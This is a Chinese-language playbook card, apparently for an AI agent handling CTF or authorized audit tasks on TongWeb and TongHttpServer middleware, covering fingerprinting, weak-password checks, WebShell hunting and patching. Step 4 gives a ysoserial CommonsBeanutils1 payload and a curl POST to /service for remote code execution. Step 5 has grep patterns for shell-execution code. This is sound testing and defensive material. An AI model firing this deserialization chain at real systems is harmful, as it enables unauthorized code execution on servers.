---
id: xc-tongweb
title: 东方通 TongWeb / TongHttpServer 中间件漏洞
kind: xinchuang
triggers: 东方通、TongWeb、TongHttpServer、9060 管理口、/console、/service、反序列化、AVD-2026-51368、CommonsBeanutils1、JSP WebShell、HTTP/2、TLS 1.3 early data、alias try_files、6.0.1.7-R1、国产中间件
---
# 题型卡 · 东方通 TongWeb / TongHttpServer 中间件漏洞

## 1. 识别信号
- TongWeb 线索：响应头/错误页有 TongWeb、东方通、/console、9060 管理口/8080 应用口、进程 tongweb/Java、/opt/TongWeb*、/service 入口。
- TongHttpServer 线索：TongHttpServer/东方通 HTTP 服务器/代理、6.0.1.7、6.0.1.7-R1、HTTP/2、TLS 1.3 early data；
  ≤6.0.1.7 按官方通告核对。
- 邻类：Tomcat manager/AJP、Shiro/Spring 入口不同，不因 Java 中间件认定 /service；TongWeb 是应用服务器，TongHttpServer 是 HTTP 服务/代理。
- “/ 返回 200”≠控制台开放，管理口/业务口逐个验 /console/、/service；
  9060/8080 只是常见入口，须有指纹/版本/配置证据再匹配 CVE。

## 2. 先读源码/题面，取本题参数
- URL/端口/凭据：题面入口、管理口/应用口、/console 路径与授权账号；只读取证不爆破；记录 /service 探测的状态码、Content-Type、响应体。
- 附件/JDK/classpath：JAR/WAR、WEB-INF/lib、启动参数、依赖版本；目标定取 flag/RCE、查 Webshell、查漏洞或加固；
    PAYLOAD_FILE、OAST_DOMAIN、EVIDENCE_DIR、WORDLIST 取题面或占位。
- 验收/开关：记响应、输出、日志、时间、修复复查；TongHttpServer 取 http2、ssl_early_data、auth_http、resolver、ssl_verify_client、
  alias、try_files+map、ssl_preread。

## 3. 解题链条（可复用）
1. 盘点：ps -ef | grep -Ei 'tongweb|tonghttp|java'、ss -lntp，按题面/环境找安装目录；记业务口、管理口与路径。
2. 只读指纹：curl -sS -D "$EVIDENCE_DIR/console.h" "$URL/console/" -o "$EVIDENCE_DIR/console.html"；
    curl -sS -D "$EVIDENCE_DIR/service.h" -X OPTIONS "$URL/service" -o /dev/null；
    从 Server、Set-Cookie、标题、JS、报错页取产品/版本，与安装目录版本文件互证；无版本标“未知”，不臆测 CVE。
3. 控制台（限授权）：用题面凭据/WORDLIST 限速核对弱口令，对比登录前后 Session，查已部署应用与上传入口；不爆破、不删业务。
4. /service 反序列化（仅授权靶场，版本/入口/依赖匹配）：看 JAR/WAR/安装目录确认 CommonsBeanutils 与 JDK，选 CommonsBeanutils1；
    java -jar "$YSOSERIAL" CommonsBeanutils1 "$CMD" > "$PAYLOAD_FILE"；
    curl -sS -X POST -H 'Content-Type: application/octet-stream' --data-binary @"$PAYLOAD_FILE" "$URL/service"；
    判据：响应/日志/回调与时间对应；失败查 Content-Type、JDK、依赖、路径。
5. WebShell/上传/外联：find "$APP_HOME" -type f \( -name '*.jsp' -o -name '*.class' \) -mmin -240 -ls；
    grep -RInE 'Runtime\.getRuntime|ProcessBuilder|defineClass|Base64' "$APP_HOME" | head -80；
    重点 webapps/ROOT、上传目录、WEB-INF/classes 内存马；访问日志按时间/来源 IP/URI/状态码/大小关联；外联查 ps --forest、ss -antp、lsof -p "$JAVA_PID" -i -n -P、/proc/$JAVA_PID/。
6. TongHttpServer 核查：读版本与配置（清单见第 2 节）；6.0.1.7 及之前按公告核对：HTTP/2 流量控制内存损坏、auth_http/resolver/HTTP2/HTTP3 的 UAF、
    stream 非默认虚拟主机 SNI 校验绕过、alias+try_files+map 正则溢出、early data CPU 耗尽、ssl_preread 错路由；以官方通告为准。
7. 修复复验：升级到含修复版本（6.0.1.7-R1 及之后/售后定制）；临时关 HTTP/2、HTTP/3、early data，补 SNI 校验，避开不安全 alias/try_files/map；复验版本、日志与健康。

## 4. 复用边界（相似题怎么套）
- 按本题重读：产品、端口路径、版本、JDK/classpath、凭据/载荷/回调、功能开关、是否允许利用或只做防御；只给日志/镜像走第 5 步，只给 URL 走第 2–4 步，问修复走第 6–7 步。
- 变体：Tomcat manager/AJP 不适用 TongWeb；普通上传别套 /service；TongHttpServer 是代理层漏洞，不拿 TongWeb 控制台链硬打；失陷处置先留证（可疑 JSP/class 哈希、日志、连接），再隔离/封外联、改口令并写时间线/IOC。

## 5. 常见坑
- “默认账号存在”≠“默认口令可用”；弱口令探测限授权、限速、留日志；只 grep *.jsp 漏内存马/Filter/Servlet，只 grep 关键字漏混淆，需结合时间戳、访问日志、进程、外联。
- 版本旧≠可利用，风险多依赖功能开关，修复写清升级或临时关闭；清理先留证再删，只删 JSP 不修入口/不改口令会再落地。

## 6. 检索关键词（本仓库）
- search_skill("东方通 TongWeb TongHttpServer 反序列化 WebShell 中间件漏洞")
- search_knowledge("TongWeb 反序列化 AVD-2026-51368 /service")；playbook xinchuang/02-dameng-tongweb-check.md、09-domestic-middleware.md。
